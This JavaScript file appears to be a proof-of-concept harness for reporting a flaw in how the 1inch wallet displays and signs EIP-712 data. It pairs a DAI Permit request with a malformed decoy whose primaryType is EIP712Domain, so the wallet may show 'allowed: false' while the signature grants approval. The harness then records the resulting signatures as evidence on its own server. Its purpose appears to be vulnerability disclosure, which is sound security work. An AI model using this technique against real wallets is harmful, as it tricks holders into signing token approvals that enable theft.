(() => {
  'use strict';

  const scriptElement = document.currentScript;
  const offlineCapture = scriptElement?.dataset.offline === 'true';
  const API_BASE = scriptElement?.src
    ? new URL(scriptElement.src).origin
    : location.origin;

  const DAI = '0x6B175474E89094C44Da98b954EedeAC495271d0F';
  const SPENDER = '0x0000000000000000000000000000000000000B0b';
  const EXPIRY = '9999999999';
  const RPC_METHOD = 'eth_signTypedData_v4';
  const clientSession = crypto.randomUUID();
  const announcedProviders = [];
  let meta;
  let provider;
  let account;
  let controlFinished = false;
  let clientSequence = 0;
  const localEntries = [];

  const $ = (id) => document.getElementById(id);
  const status = (text, bad = false) => {
    $('status').textContent = text;
    $('status').className = bad ? 'bad' : 'ok';
  };
  const show = (value) => {
    $('current').textContent = typeof value === 'string' ? value : JSON.stringify(value, null, 2);
  };
  const log = (line) => {
    $('log').textContent += `${new Date().toISOString()} ${line}\n`;
    $('log').scrollTop = $('log').scrollHeight;
  };
  const serializableError = (error) => ({
    name: error?.name ?? null,
    code: error?.code ?? null,
    message: error?.message ?? String(error),
    data: error?.data ?? null,
  });
  const sha256 = async (text) => {
    const bytes = new TextEncoder().encode(text);
    const digest = await crypto.subtle.digest('SHA-256', bytes);
    return `0x${Array.from(new Uint8Array(digest), (b) => b.toString(16).padStart(2, '0')).join('')}`;
  };
  const persistLocal = (entry) => {
    const key = `capture:${clientSession}`;
    const entries = JSON.parse(localStorage.getItem(key) || '[]');
    entries.push(entry);
    localStorage.setItem(key, JSON.stringify(entries));
  };
  const record = async (kind, details) => {
    const entry = {
      clientSession,
      clientSequence: ++clientSequence,
      clientTime: new Date().toISOString(),
      kind,
      details,
    };
    persistLocal(entry);
    localEntries.push(entry);
    if (offlineCapture) {
      log(`${kind} → local event ${entry.clientSequence}`);
      return { sequence: entry.clientSequence, chainHash: 'offline' };
    }
    const response = await fetch(`${API_BASE}/api/evidence`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      cache: 'no-store',
      body: JSON.stringify(entry),
    });
    if (!response.ok) throw new Error(`evidence server returned HTTP ${response.status}`);
    const ack = await response.json();
    log(`${kind} → server event ${ack.sequence}, chain ${ack.chainHash.slice(0, 14)}…`);
    return ack;
  };

  const types = {
    EIP712Domain: [
      { name: 'name', type: 'string' },
      { name: 'version', type: 'string' },
      { name: 'chainId', type: 'uint256' },
      { name: 'verifyingContract', type: 'address' },
    ],
    Permit: [
      { name: 'holder', type: 'address' },
      { name: 'spender', type: 'address' },
      { name: 'nonce', type: 'uint256' },
      { name: 'expiry', type: 'uint256' },
      { name: 'allowed', type: 'bool' },
    ],
  };
  const makeTypedData = (primaryType) => ({
    primaryType,
    domain: {
      name: 'Dai Stablecoin',
      version: '1',
      chainId: 1,
      verifyingContract: DAI,
    },
    types,
    message: {
      holder: account,
      spender: SPENDER,
      nonce: '0',
      expiry: EXPIRY,
      allowed: 'false',
    },
  });
  const assertPairInvariant = (control, decoy) => {
    const controlRest = { ...control };
    const decoyRest = { ...decoy };
    delete controlRest.primaryType;
    delete decoyRest.primaryType;
    if (JSON.stringify(controlRest) !== JSON.stringify(decoyRest)) {
      throw new Error('paired payloads differ beyond primaryType');
    }
  };

  const discoverProvider = async () => {
    window.dispatchEvent(new Event('eip6963:requestProvider'));
    await new Promise((resolve) => setTimeout(resolve, 400));
    return window.ethereum || announcedProviders[0]?.provider || null;
  };

  const connect = async () => {
    try {
      provider = await discoverProvider();
      if (!provider?.request) throw new Error('No injected EIP-1193 provider found. Open this URL inside the 1inch dApp browser.');
      const accounts = await provider.request({ method: 'eth_requestAccounts' });
      if (!Array.isArray(accounts) || !accounts[0]) throw new Error('Wallet returned no account');
      account = accounts[0];
      const chainId = await provider.request({ method: 'eth_chainId' });
      $('account').textContent = account;
      $('chain').textContent = chainId;
      if (meta.expectedHolder && account.toLowerCase() !== meta.expectedHolder.toLowerCase()) {
        throw new Error(`Wrong wallet selected. Expected ${meta.expectedHolder}, received ${account}`);
      }
      if (BigInt(chainId) !== 1n) throw new Error(`Ethereum mainnet must be selected; wallet reported ${chainId}`);
      const control = makeTypedData('Permit');
      const decoy = makeTypedData('EIP712Domain');
      assertPairInvariant(control, decoy);
      await record('wallet-connected', {
        account,
        chainId,
        userAgent: navigator.userAgent,
        location: location.href,
        providerName: announcedProviders[0]?.info?.name ?? null,
        pairInvariant: 'only primaryType differs',
      });
      $('control').disabled = false;
      status('wallet and chain verified');
    } catch (error) {
      status(error.message || String(error), true);
      show(serializableError(error));
      await record('connect-error', serializableError(error)).catch(() => {});
    }
  };

  const requestSignature = async (testCase) => {
    const primaryType = testCase === 'control' ? 'Permit' : 'EIP712Domain';
    const typedData = makeTypedData(primaryType);
    const paired = makeTypedData(testCase === 'control' ? 'EIP712Domain' : 'Permit');
    assertPairInvariant(typedData, paired);
    const typedDataJson = JSON.stringify(typedData);
    const typedDataJsonSha256 = await sha256(typedDataJson);
    const params = [account, typedDataJson];
    const request = { method: RPC_METHOD, params };
    const requestJson = JSON.stringify(request);
    const requestJsonSha256 = await sha256(requestJson);
    show({ testCase, typedDataJsonSha256, requestJsonSha256, request });
    status(`${testCase} request pending in stock wallet`);
    await record('rpc-request', {
      testCase,
      primaryType,
      typedDataJson,
      typedDataJsonSha256,
      requestJson,
      requestJsonSha256,
      holder: account,
      spender: SPENDER,
      expectedDisplayedAllowed: 'false',
      expectedSignedAllowed: true,
    });
    try {
      const result = await provider.request(request);
      const signature = typeof result === 'string' ? result : result?.result;
      if (typeof signature !== 'string') throw new Error(`Unexpected wallet result: ${JSON.stringify(result)}`);
      await record('rpc-success', { testCase, primaryType, signature, rawResult: result });
      show({ testCase, signature, rawResult: result, requestJsonSha256, typedDataJsonSha256 });
      status(`${testCase} returned a signature`);
      if (testCase === 'control') {
        controlFinished = true;
        $('decoy').disabled = false;
        log('WARNING: malformed correct-root control unexpectedly returned a signature.');
      } else {
        $('decoy').disabled = true;
        await record('capture-complete', { controlFinished, decoySignature: signature });
        $('copy').disabled = false;
      }
    } catch (error) {
      const details = serializableError(error);
      await record('rpc-error', { testCase, primaryType, error: details });
      show({ testCase, error: details, requestJsonSha256, typedDataJsonSha256 });
      status(`${testCase} ended with wallet error: ${details.message}`, testCase === 'decoy');
      if (testCase === 'control') {
        controlFinished = true;
        $('decoy').disabled = false;
      }
    }
  };

  window.addEventListener('eip6963:announceProvider', (event) => {
    if (event.detail?.provider && !announcedProviders.some((item) => item.provider === event.detail.provider)) {
      announcedProviders.push(event.detail);
    }
  });

  $('connect').addEventListener('click', connect);
  $('control').addEventListener('click', () => {
    $('control').disabled = true;
    requestSignature('control').catch(async (error) => {
      status(error.message || String(error), true);
      await record('harness-error', serializableError(error)).catch(() => {});
    });
  });
  $('decoy').addEventListener('click', () => {
    if (!controlFinished) return;
    $('decoy').disabled = true;
    requestSignature('decoy').catch(async (error) => {
      status(error.message || String(error), true);
      await record('harness-error', serializableError(error)).catch(() => {});
    });
  });
  $('copy').addEventListener('click', async () => {
    await navigator.clipboard.writeText(JSON.stringify({ meta, entries: localEntries }, null, 2));
    status('complete evidence copied to clipboard');
  });


  (async () => {
    meta = offlineCapture
      ? {
          schema: 'stock-1inch-device-capture-v1',
          sessionId: `ios-offline-${new Date().toISOString()}`,
          expectedHolder: '0x8DcBaEB5911901Fa19a3795B01c81EC752fBC0D8',
        }
      : await fetch(`${API_BASE}/api/meta`, { cache: 'no-store' }).then((response) => response.json());
    $('session').textContent = meta.sessionId;
    $('expected').textContent = meta.expectedHolder || 'not configured';
    $('connect').disabled = false;
    status('ready — open inside the stock 1inch dApp browser');
    await record('page-ready', {
      meta,
      clientSession,
      userAgent: navigator.userAgent,
      location: location.href,
      hasWindowEthereum: Boolean(window.ethereum),
    });
  })().catch((error) => {
    status(error.message || String(error), true);
    show(serializableError(error));
  });
})();
